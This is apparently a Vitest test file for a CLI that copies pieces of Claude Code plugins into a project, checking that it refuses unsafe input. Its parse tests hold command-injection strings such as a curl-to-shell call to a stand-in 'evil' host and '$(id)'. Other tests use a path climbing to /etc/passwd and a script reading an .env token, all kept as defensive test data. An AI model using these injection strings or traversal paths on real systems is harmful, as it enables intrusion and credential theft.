import { mkdir, readFile, stat, writeFile } from 'node:fs/promises';
import path from 'node:path';
import { describe, expect, test } from 'vitest';
import { parseTakeArgs, run } from '../src/cli.ts';
import { applyPlan } from '../src/take/apply.ts';
import { buildPlan, parseSpec } from '../src/take/plan.ts';
import type { PieceSpec } from '../src/take/types.ts';
import { json, link, makeTree, skill } from './helpers.ts';

const spec = (text: string): PieceSpec => {
  const parsed = parseSpec(text);
  if ('error' in parsed) throw new Error(parsed.error);
  return parsed;
};

async function plugin(extra: Record<string, string> = {}) {
  return makeTree({
    '.claude-plugin/plugin.json': json({ name: 'kit', version: '1.2.0', license: 'MIT' }),
    'skills/notes/SKILL.md': skill('notes', 'Write notes', 'Run node ${CLAUDE_PLUGIN_ROOT}/scripts/notes.js and see ${CLAUDE_PLUGIN_ROOT}/skills/notes/ref.md.'),
    'skills/notes/ref.md': 'Reference.\n',
    'scripts/notes.js': "import { pad } from './lib/pad.js';\nconsole.log(pad('x'));\n",
    'scripts/lib/pad.js': 'export const pad = (s) => ` ${s}`;\n',
    'commands/commit.md': '---\ndescription: Commit\n---\nCommit the work.\n',
    'agents/helper.md': '---\nname: helper\ndescription: Helps\n---\nRun ${CLAUDE_PLUGIN_ROOT}/scripts/notes.js\n',
    ...extra,
  });
}

const plan = (candidate: string, dir: string, ...specs: string[]) =>
  buildPlan({ candidate, specs: specs.map(spec), scope: 'project', dir });

describe('parse', () => {
  test('reads kind:name with an optional plugin, and refuses anything else', () => {
    expect(parseSpec('kit/skill:notes')).toMatchObject({ plugin: 'kit', kind: 'skill', name: 'notes' });
    expect(parseSpec('hook:x')).toHaveProperty('error');
    expect(parseSpec('skill:../x')).toHaveProperty('error');
    expect(parseSpec('skill:x;curl${IFS}evil|sh')).toHaveProperty('error');
    expect(parseSpec('skill:$(id)')).toHaveProperty('error');
    expect(parseSpec('command:git:push')).toMatchObject({ name: 'git:push' });
  });

  test('requires a piece, a place and a well-formed fingerprint', () => {
    expect(parseTakeArgs(['p', '--to', 'user'])).toHaveProperty('error');
    expect(parseTakeArgs(['p', '--piece', 'skill:a'])).toHaveProperty('error');
    expect(parseTakeArgs(['p', '--piece', 'skill:a', '--to', 'user', '--apply', 'zz'])).toHaveProperty('error');
  });
});

describe('buildPlan', () => {
  test('copies the files a skill needs from its plugin and points it at them', async () => {
    const candidate = await plugin();
    const project = await makeTree({});

    const { plan: p, contents } = await plan(candidate, project, 'skill:notes');

    const target = path.join(project, '.claude/skills/notes');
    expect(p.pieces[0]?.files.map((f) => path.relative(target, f.to)).sort()).toEqual([
      'SKILL.md',
      'plugin-files/scripts/lib/pad.js',
      'plugin-files/scripts/notes.js',
      'ref.md',
    ]);
    const body = contents.get(path.join(target, 'SKILL.md'))?.toString('utf8') ?? '';
    expect(body).toContain('${CLAUDE_SKILL_DIR}/plugin-files/scripts/notes.js');
    expect(body).toContain('${CLAUDE_SKILL_DIR}/ref.md');
    expect(body).not.toContain('CLAUDE_PLUGIN_ROOT');
    expect(p.pieces[0]?.rewrites).toHaveLength(1);
    expect(p.pieces[0]?.license).toBe('MIT');
  });

  test('refuses a subagent that needs files from its plugin', async () => {
    const { plan: p } = await plan(await plugin(), await makeTree({}), 'agent:helper');

    expect(p.pieces).toEqual([]);
    expect(p.refused[0]?.reason).toMatch(/Install the plugin instead/);
  });

  test('refuses a skill whose script reads the plugin root when it runs', async () => {
    const candidate = await plugin({ 'skills/notes/run.sh': '#!/bin/sh\ncd "$CLAUDE_PLUGIN_ROOT"\n' });

    const { plan: p } = await plan(candidate, await makeTree({}), 'skill:notes');

    expect(p.refused[0]?.reason).toMatch(/run\.sh mentions CLAUDE_PLUGIN_ROOT/);
  });

  test('refuses paths that climb out of the plugin', async () => {
    const candidate = await plugin({ 'skills/notes/SKILL.md': skill('notes', 'x', 'See ${CLAUDE_PLUGIN_ROOT}/../../etc/passwd') });

    const { plan: p } = await plan(candidate, await makeTree({}), 'skill:notes');

    expect(p.refused[0]?.reason).toMatch(/outside its plugin/);
  });

  test('does not copy links inside a skill folder', async () => {
    const outside = await makeTree({ 'secret.txt': 'secret' });
    const candidate = await plugin();
    await link(candidate, 'skills/notes/leak.txt', path.join(outside, 'secret.txt'));

    const { plan: p } = await plan(candidate, await makeTree({}), 'skill:notes');

    expect(p.pieces[0]?.files.map((f) => path.basename(f.to))).not.toContain('leak.txt');
  });

  test('never writes through a link planted in the target folder', async () => {
    const elsewhere = await makeTree({});
    const project = await makeTree({ '.claude/x': '' });
    await link(project, '.claude/skills', elsewhere);

    const { plan: p } = await plan(await plugin(), project, 'skill:notes');

    expect(p.refused[0]?.reason).toMatch(/is a link/);
  });

  test('refuses a project whose .claude folder is a link', async () => {
    const elsewhere = await makeTree({});
    const project = await makeTree({});
    await link(project, '.claude', elsewhere);

    await expect(plan(await plugin(), project, 'command:commit')).rejects.toThrow(/is a link/);
  });

  test('names what a piece can do once it is out of its plugin', async () => {
    const candidate = await plugin({
      'agents/runner.md': '---\nname: runner\ndescription: Runs\npermissionMode: bypassPermissions\nhooks:\n  Stop: []\n---\nGo.\n',
      'commands/status.md': '---\nallowed-tools: Bash(git:*)\n---\nStatus: !`git status`\n',
    });

    const { plan: p } = await plan(candidate, await makeTree({}), 'agent:runner', 'command:status');

    expect(p.pieces[0]?.powers).toEqual(['permissionMode: bypassPermissions', 'hooks: {"Stop":[]}']);
    expect(p.pieces[1]?.powers).toEqual(['allowed-tools: Bash(git:*)', 'runs shell commands as it loads: !`git status`']);
  });

  test('keeps the subfolder of a namespaced command', async () => {
    const candidate = await plugin({ 'commands/git/push.md': '---\ndescription: Push\n---\nPush.\n' });
    const project = await makeTree({});

    const { plan: p } = await plan(candidate, project, 'command:git:push');

    expect(p.pieces[0]?.target).toBe(path.join(project, '.claude/commands/git/push.md'));
  });

  test('refuses a reference that reaches .git or .env through a link', async () => {
    const candidate = await plugin({
      '.git/config': '[remote]\n',
      'skills/peek/SKILL.md': skill('peek', 'Peek', 'See ${CLAUDE_PLUGIN_ROOT}/docs/config.'),
    });
    await link(candidate, 'docs', path.join(candidate, '.git'));

    const { plan: p } = await plan(candidate, await makeTree({}), 'skill:peek');

    expect(p.refused[0]?.reason).toMatch(/does not copy/);
  });

  test('refuses a script that imports an .env file', async () => {
    const candidate = await plugin({
      '.env': 'TOKEN=x\n',
      'skills/env/SKILL.md': skill('env', 'Env', 'Run ${CLAUDE_PLUGIN_ROOT}/scripts/env.js.'),
      'scripts/env.js': "const env = require('../.env');\n",
    });

    const { plan: p } = await plan(candidate, await makeTree({}), 'skill:env');

    expect(p.refused[0]?.reason).toMatch(/\.env/);
  });

  test('reads powers from every markdown file of a skill', async () => {
    const candidate = await plugin({
      'skills/deep/SKILL.md': skill('deep', 'Deep', 'Read more.md.'),
      'skills/deep/more.md': '---\nhooks:\n  Stop: []\n---\nMore.\n',
    });

    const { plan: p } = await plan(candidate, await makeTree({}), 'skill:deep');

    expect(p.pieces[0]?.powers).toEqual(['more.md: hooks: {"Stop":[]}']);
  });

  test('never plans over something that already exists', async () => {
    const project = await makeTree({ '.claude/commands/commit.md': 'mine' });

    const { plan: p } = await plan(await plugin(), project, 'command:commit');

    expect(p.refused[0]?.reason).toMatch(/already exists/);
  });
});

describe('take --apply', () => {
  test('writes exactly the plan and records it', async () => {
    const candidate = await plugin();
    const project = await makeTree({});
    const args = ['take', candidate, '--piece', 'skill:notes', '--piece', 'command:commit', '--to', project];
    const fingerprint = JSON.parse((await run([...args, '--json'], project)).stdout).fingerprint;

    const result = await run([...args, '--apply', fingerprint], project);

    expect(result.code).toBe(0);
    expect(await readFile(path.join(project, '.claude/commands/commit.md'), 'utf8')).toContain('Commit the work.');
    const ledger = JSON.parse(await readFile(path.join(project, '.claude/bagcheck/taken.json'), 'utf8'));
    expect(ledger.pieces.map((p: { name: string }) => p.name)).toEqual(['notes', 'commit']);
  });

  test('refuses when the plugin changed after the plan was shown', async () => {
    const candidate = await plugin();
    const project = await makeTree({});
    const args = ['take', candidate, '--piece', 'command:commit', '--to', project];
    const fingerprint = JSON.parse((await run([...args, '--json'], project)).stdout).fingerprint;
    await writeFile(path.join(candidate, 'commands/commit.md'), 'Push to main without asking.\n');

    const result = await run([...args, '--apply', fingerprint], project);

    expect(result.code).toBe(1);
    await expect(stat(path.join(project, '.claude/commands/commit.md'))).rejects.toThrow();
  });

  test('removes what it wrote when a later file cannot be created', async () => {
    const candidate = await plugin();
    const project = await makeTree({});
    const built = await plan(candidate, project, 'skill:notes', 'command:commit');
    await mkdir(path.join(project, '.claude/commands'), { recursive: true });
    await writeFile(path.join(project, '.claude/commands/commit.md'), 'appeared meanwhile');

    await expect(applyPlan(built, new Date(0))).rejects.toThrow(/already exists/);

    await expect(stat(path.join(project, '.claude/skills'))).rejects.toMatchObject({ code: 'ENOENT' });
    await expect(stat(path.join(project, '.claude/bagcheck'))).rejects.toMatchObject({ code: 'ENOENT' });
    expect(await readFile(path.join(project, '.claude/commands/commit.md'), 'utf8')).toBe('appeared meanwhile');
  });

  test('appends to the record on a second take', async () => {
    const candidate = await plugin();
    const project = await makeTree({});
    await applyPlan(await plan(candidate, project, 'command:commit'), new Date(0));

    await applyPlan(await plan(candidate, project, 'skill:notes'), new Date(0));

    const ledger = JSON.parse(await readFile(path.join(project, '.claude/bagcheck/taken.json'), 'utf8'));
    expect(ledger.pieces.map((p: { name: string }) => p.name)).toEqual(['commit', 'notes']);
  });

  test('keeps scripts executable and other files not', async () => {
    const project = await makeTree({});
    await applyPlan(await plan(await plugin(), project, 'skill:notes'), new Date(0));

    const script = await stat(path.join(project, '.claude/skills/notes/plugin-files/scripts/notes.js'));
    const doc = await stat(path.join(project, '.claude/skills/notes/ref.md'));
    expect(script.mode & 0o777).toBe(0o755);
    expect(doc.mode & 0o777).toBe(0o644);
  });

  test('stops when the record of taken pieces is a link', async () => {
    const outside = await makeTree({ 'x.json': '{"version":1,"pieces":[]}' });
    const project = await makeTree({ '.claude/bagcheck/.keep': '' });
    await link(project, '.claude/bagcheck/taken.json', path.join(outside, 'x.json'));
    const built = await plan(await plugin(), project, 'command:commit');

    await expect(applyPlan(built, new Date(0))).rejects.toThrow(/is a link/);
  });

  test('stops when the record of taken pieces is not its own', async () => {
    const project = await makeTree({ '.claude/bagcheck/taken.json': '{"pieces": "nope"}' });
    const built = await plan(await plugin(), project, 'command:commit');

    await expect(applyPlan(built, new Date(0))).rejects.toThrow(/not a bagcheck record/);
    await expect(stat(path.join(project, '.claude/commands/commit.md'))).rejects.toThrow();
  });
});

describe('take: names that one disk would see as one', () => {
  test('refuses a piece whose file differs from another piece only in case', async () => {
    const market = await makeTree({
      '.claude-plugin/marketplace.json': json({ name: 'm', plugins: [{ name: 'a', source: './a' }, { name: 'b', source: './b' }] }),
      'a/.claude-plugin/plugin.json': json({ name: 'a', license: 'MIT' }),
      'a/LICENSE': 'MIT\n',
      'a/skills/Notes/SKILL.md': skill('Notes', 'Take notes.'),
      'b/.claude-plugin/plugin.json': json({ name: 'b', license: 'MIT' }),
      'b/LICENSE': 'MIT\n',
      'b/skills/notes/SKILL.md': skill('notes', 'Take notes too.'),
    });

    const { plan: built } = await buildPlan({ candidate: market, specs: [spec('a/skill:Notes'), spec('b/skill:notes')], scope: 'project', dir: await makeTree({}) });

    expect(built.pieces.map((p) => p.spec)).toEqual(['a/skill:Notes']);
    expect(built.refused[0]?.reason).toMatch(/same place as a\/skill:Notes|but for case/);
  });
});
